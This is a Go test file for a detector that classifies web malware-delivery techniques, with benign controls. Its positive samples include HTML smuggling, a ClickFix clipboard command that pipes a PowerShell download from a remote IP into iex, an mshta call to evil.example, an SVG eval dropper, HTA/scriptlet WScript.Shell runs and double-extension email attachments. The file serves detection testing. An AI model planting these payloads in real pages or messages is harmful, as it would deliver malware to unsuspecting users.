package tradecraft

import "testing"

func TestWebDeliveryVectors(t *testing.T) {
	positives := []struct {
		name, sample, wantClass string
	}{
		{"html smuggling blob", `<script>const b = Uint8Array.from(atob(p), c => c.charCodeAt(0)); const u = URL.createObjectURL(new Blob([b], {type:'application/octet-stream'})); a.download = "invoice.iso"; a.click();</script>`, classHTMLSmuggling},
		{"html smuggling ie", `<script>var arr = new Uint8Array(atob(s).length); window.navigator.msSaveOrOpenBlob(new Blob([arr]), "doc.zip");</script>`, classHTMLSmuggling},
		{"clickfix powershell", `<script>navigator.clipboard.writeText('powershell.exe -w hidden -c "iwr http://198.51.100.1/a | iex"');</script>`, classClickFix},
		{"clickfix mshta", `<script>document.execCommand('copy'); // Press Win + R and paste mshta https://evil.example/v.hta</script>`, classClickFix},
		{"svg script dropper", `<svg xmlns="http://www.w3.org/2000/svg" onload="eval(atob('YWxlcnQoMSk='))"></svg>`, classSVGDropper},
		{"hta activex", `<HTA:APPLICATION ID="o" WINDOWSTATE="minimize"/><script>new ActiveXObject("WScript.Shell").Run("powershell -enc AAAA");</script>`, classHTAScriptlet},
		{"sct scriptlet", `<?XML version="1.0"?><scriptlet><registration progid="x"/><script language="JScript">var r = new ActiveXObject("WScript.Shell").Run("cmd.exe");</script></scriptlet>`, classHTAScriptlet},
		{"eml double ext", "MIME-Version: 1.0\nContent-Disposition: attachment; filename=\"invoice.pdf.exe\"\n", classEmailSmuggle},
		{"eml base64 iso", "Content-Type: application/octet-stream\nContent-Transfer-Encoding: base64\nContent-Disposition: attachment; filename=\"shipment.iso\"\n", classEmailSmuggle},
	}

	for _, tc := range positives {
		t.Run(tc.name, func(t *testing.T) {
			res := Analyze([]byte(tc.sample), Options{})
			found := false
			for _, f := range res.Findings {
				if f.Class == tc.wantClass {
					found = true
					break
				}
			}
			if !found {
				t.Errorf("%s: expected %s, got %+v", tc.name, tc.wantClass, res.Findings)
			}
		})
	}

	benign := []struct {
		name, sample string
	}{
		{"plain svg icon", `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24"><path d="M12 2L2 22h20z"/></svg>`},
		{"clipboard copy button", `<script>navigator.clipboard.writeText("https://docs.example.com/install");</script>`},
		{"csv export blob", `<script>const u = URL.createObjectURL(new Blob([csv], {type:'text/csv'})); a.download = "report.csv";</script>`},
		{"plain eml pdf", "Content-Transfer-Encoding: base64\nContent-Disposition: attachment; filename=\"quarterly-report.pdf\"\n"},
	}
	for _, tc := range benign {
		t.Run("benign_"+tc.name, func(t *testing.T) {
			res := Analyze([]byte(tc.sample), Options{})
			if res.Detected() {
				t.Errorf("benign %s flagged: %+v", tc.name, res.Findings)
			}
		})
	}
}
